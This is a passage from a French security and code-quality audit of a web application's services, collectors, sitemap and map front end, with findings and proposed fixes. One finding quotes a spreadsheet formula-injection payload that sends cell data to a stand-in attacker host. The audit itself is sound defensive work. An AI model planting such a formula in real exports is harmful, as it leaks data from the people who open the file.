- **Constat** : champs concaténés avec `;` sans guillemets ni échappement ; seul `\n` est retiré (pas `\r`, `;`, guillemets) ; aucune neutralisation des cellules commençant par `=`, `+`, `-`, `@`.
- **Scénario** : une structure contenant `ABC; Association` décale toutes les colonnes ; un contributeur fait publier `=HYPERLINK("https://attaquant.example/"&A2)` → formule interprétée à l'ouverture dans Excel/LibreOffice.
- **Correction** : `league/csv` (déjà une dépendance) pour l'échappement ; préfixer d'une apostrophe les cellules dangereuses après suppression des espaces initiaux ; tests avec `;`, CRLF, guillemets, formules.

### M36. Dates de sources affichées figées alors que la résolution automatique suit les dernières révisions
- **Fichiers** : `config/abc.php:9-11,25-49`, `app/Services/DataGouvResolver.php:63`, `app/Services/StatsService.php:55`.
- **Scénario** : l'OFB publie un nouveau CSV, le collect l'ingère (si C13 est corrigé) mais `/api/meta` continue d'annoncer l'ancienne date codée en dur dans `source_dates`.
- **Correction** : persister la date `last_modified`/publication de la ressource réellement ingérée après chaque collect réussi et l'exposer ; garder la date pinnée comme repli.

### M37. AnomalyService : sentinelles `(0,0)` traitées comme de vrais points + anomalie jamais réinitialisée
- **Fichiers** : `app/Services/AnomalyService.php:40-46,106-135,167-187`.
- **Constat** : (a) les communes `lon=0/lat=0` (cf. C12) sont prises pour de vrais points → centroïde médian faussé, deux communes marquées à plus de 100 km, ajouts valides refusés ; (b) les groupes de moins de deux points et les lignes sans coordonnées sont ignorés **sans réinitialisation** → une ancienne `anomalie=true` et sa distance restent affichées indéfiniment après correction.
- **Correction** : filtrer partout avec `(lon != 0 OR lat != 0)` (comme `GeoJsonService`/`StatsService`) ; réinitialiser `anomalie`/`distance_centre_km` pour toutes les lignes au début du recalcul.

### M38. `projectStateOf` cast les années nulles en `0` → un retrait peut écrire `annee_debut=0` **[vérifié partiel]**
- **Fichiers** : `app/Services/ContributionService.php:396-400,1024-1035`.
- **Constat** : `(int) null === 0` ; comme les clés de dates sont toujours présentes dans l'audit, retirer même une contribution `note` ou `statut` peut restaurer `annee_debut=0` / `annee_fin=0`.
- **Correction** : préserver les `null` sans cast ; ne restaurer les dates que pour les contributions de type `date_debut`.

### M39. API V1 : géométrie et propriétés « commune principale » choisies indépendamment
- **Fichiers** : `app/Services/ApiV1Service.php:424-447`.
- **Constat** : si la première commune triée est non géocodée et la seconde valide, l'API retourne les **coordonnées de la seconde** avec le **code/département/région de la première** ; le test `lon != 0 && lat != 0` y est incohérent avec le `OR` utilisé ailleurs.
- **Correction** : choisir une seule commune principale avec une règle de validité commune, utilisée pour la géométrie et toutes les propriétés.

### M40. Fusion de projets : perte de données + échec SQL sur financements en doublon
- **Fichiers** : `app/Services/ProjectMergeService.php:86-89,221-234,245-264`.
- **Constat** : (a) la fusion supprime les données actives du doublon sans les réunir — `lien` de vérification perdu si les deux projets en ont un, `documents_json` de l'enrichissement abandonné (seule `description` est concaténée) ; (b) les financements sont déplacés en masse sans dédoublonnage → la contrainte unique `(project_id, source, ligne_id)` fait échouer toute la fusion par exception SQL.
- **Correction** : règles explicites de fusion de tous les champs/documents avec tests de non-perte ; détecter les conflits de clé unique avant migration des financements.

### M41. Déduplication Fonds vert par `LIKE '%ligneId%'` → faux masquages
- **Fichiers** : `app/Collectors/FondsVertCollector.php:216-233`, `app/Services/VerificationService.php:144-162`.
- **Scénario** : le dossier `123` peut être masqué par `9123` ; une ligne d'une autre année/projet peut disparaître à tort (filtrage par `ligne_id` seul).
- **Correction** : identité structurée exacte `(source, année, ligne_id)` dans les deux requêtes (colonnes dédiées ou requêtes JSON).

### M42. N+1 massif au géocodage et au calcul d'anomalies
- **Fichiers** : `app/Services/GeocodeService.php:56-68`, `app/Services/AnomalyService.php:167-187`.
- **Constat** : `GeoCache::find()` puis un `UPDATE` par code distinct ; un `UPDATE` par commune pour les anomalies → dizaines de milliers de requêtes et timeouts de collect.
- **Correction** : recharger le cache en une requête ; updates groupés par lots ou tables temporaires.

### M43. Patrimoine INPN : communes `anomalie=true` incluses dans l'éligibilité
- **Fichiers** : `app/Services/PatrimoineFicheService.php:568-570`, `app/Services/SitemapService.php:98-102,247-277`.
- **Scénario** : un zonage ne touchant qu'une commune erronée obtient une fiche publique et une URL sitemap indues (les autres périmètres excluent ces communes).
- **Correction** : filtrer `anomalie=false` et codes non vides dans `codesCommunesAbc()` et les requêtes sitemap INPN.

### M44. `statut_maj_at` jamais mis à jour → `lastmod` du sitemap figé
- **Fichiers** : `app/Services/StatusRecomputeService.php:70-80`, `app/Services/SitemapService.php:90-92`.
- **Scénario** : pour un projet hérité où la colonne est non nulle, le sitemap la privilégie indéfiniment sur `updated_at` → un changement de statut en 2026 conserve un `<lastmod>` de 2022.
- **Correction** : mettre `statut_maj_at` à jour lors d'un changement de statut, ou utiliser le plus récent des deux timestamps.

### M45. `SlugHealthService` calcule les alias depuis `nom` au lieu de `nom_affiche`
- **Fichiers** : `app/Services/SlugHealthService.php:71-80,197-240`.
- **Scénario** : pour un projet avec `nom_corrige`, l'outil peut créer une redirection depuis l'ancien nom source tout en ignorant l'URL dérivée du nom réellement affiché.
- **Correction** : utiliser systématiquement `nom_affiche` (`nom_corrige ?? nom`) ; couvrir les projets corrigés dans les tests.

### M46. `GeocodeService::communeDetail()` ne capture pas les exceptions réseau
- **Fichiers** : `app/Services/GeocodeService.php:95-105`.
- **Constat** : contrairement au contrat documenté, un timeout de `geo.api.gouv.fr` produit une 500 au lieu de `null`, et peut interrompre une application de contribution après des écritures partielles (cf. M19).
- **Correction** : capturer `ConnectionException`/timeouts, timeout explicite, retour `null` ou erreur retryable selon le contrat.

### M47. `doublon_decisions` absente des exports de déploiement et du fallback de backup
- **Fichiers** : `app/Services/SqlDumpService.php:17-36`, `app/Console/Commands/ExportDeployCommand.php:22`, table créée par `database/migrations/2026_10_22_170000_create_doublon_decisions_table.php`.
- **Scénario** : après déploiement, les décisions « ce ne sont pas des doublons » sont absentes → le prochain collect recrée des alertes « Doublon suspect » déjà tranchées.
- **Correction** : ajouter la table au dump et au fallback ; test comparant toutes les tables métier aux tables effectivement exportées.

---

## Basses

### B1. Export d'image non sérialisé, erreurs invisibles
- **Fichiers** : `resources/js/Components/MapExplorer.vue:522-530,702-703`, `resources/js/map/exportImage.js:66-126`.
- Pas de garde `exporting`, boutons non désactivés, aucun `catch` : exports concurrents qui corrompent la carte/l'image, ou erreur réseau muette. **Fix** : refuser tout nouvel export si `exporting`, désactiver les boutons, `try/catch/finally` avec message utilisateur.

### B2. Recherche de la carte sensible à la casse et aux espaces
- **Fichier** : `resources/js/map/constants.js:139` — `hay` est en minuscules mais `s.q` n'est ni trimé ni lowercasé : `LOXE` ou ` Loxeville ` ne retourne rien. **Fix** : `const q = s.q.trim().toLowerCase()`.

### B3. Compteur de points faux pour les projets regroupés
- **Fichier** : `resources/js/Components/MapExplorer.vue:352,362-366` (aide ligne 644) — un centroïde multi-communes compte pour 1 point dans `countLine` alors que l'aide affirme le contraire. **Fix** : compteur de features distinct (`e.feats.length`).

### B4. `/api/diag` public trop verbeux
- **Fichiers** : `routes/api.php:98`, `app/Http/Controllers/Api/DiagController.php:15-19` — expose chemin absolu du serveur, version PHP, présence du `.env`, driver DB, état du mot de passe admin : de quoi préparer des attaques ciblées. **Fix** : supprimer la route publique ou la restreindre aux admins, statut minimal.

### B5. Horaires du scheduler en UTC et non en heure de Paris
- **Fichiers** : `config/app.php:68`, `routes/console.php:16,28,34,41` — aucun `schedule_timezone` : le rappel de 09:00 part à 10h/11h à Paris, backups et collect décalés. **Fix** : `'schedule_timezone' => 'Europe/Paris'` (sans changer le fuseau UTC des timestamps) ou `->timezone('Europe/Paris')` par événement.

### B6. Point d'attention : le collect écrit dans `audit_log` et `verifications`
- **Fichiers** : `app/Services/CollectService.php:224-267` (alertes `alerte_collect`), `app/Collectors/FondsVertCollector.php:120-129,203-233`, `app/Services/DoublonSuspectService.php:60-77` (worklist).
- L'invariant AGENTS.md n°1 dit « le collect ne touche jamais… `verifications`, `contributions`, `audit_log` ». L'**esprit** de l'invariant (ne jamais détruire le travail humain) semble respecté — il s'agit d'écritures d'alertes/worklist documentées — mais la **lettre** est violée. **À arbitrer** : préciser l'invariant dans AGENTS.md ou sortir ces écritures du chemin de collect.

---

## Points vérifiés sains

- Pin `vue` **3.5.43 exact** respecté dans `package.json` et `package-lock.json` (piège SSR documenté dans AGENTS.md) — aucun contournement trouvé.
- `CacheApiResponse` : le cas HEAD (corps vide) est correctement exclu du cache ; les corps vides ne sont jamais stockés.
- `CollectService::deleteStaleProjects` : gardes « ids ingérés vides » et « > 50 % de la base » présentes ; le piège `NOT IN` avec `projet_id NULL` est explicitement traité (`whereNotNull`).
- `ContributionAnonymeService` : IP jamais en clair (HMAC), purge 30 j planifiée, raisons de refus en liste fermée, spam jamais reproduit publiquement, `hash_equals` pour les signatures.
- Honeypot du canal anonyme : rejet silencieux avec fausse référence, rien n'est stocké.

## Priorisation suggérée

1. **Immédiat (sécurité)** : C1 (XSS), C2 (fuite jeton Matomo), C3 (GET signé), M5 (URL `javascript:`), B4 (`/api/diag`).
2. **Intégrité des données / invariant « travail humain »** : C4, C5, C6, C7, C14, C15, M38, M40.
3. **Exploitabilité / exploitation** : C8, C9, C10, C11, C12, C13, C16, C17, M23, M27, M30, M31, M32.
4. **Confort et robustesse front** : M4, M6→M18, B1→B3.
5. **Hygiène** : M33→M47, B5, B6.

> Rappel AGENTS.md : tout correctif touchant le front doit passer par un build complet
> (client + SSR) et une relance de `ssr:watchdog --restart` au déploiement ; toute
> nouvelle page publique doit rejoindre les deux footers et le sitemap.
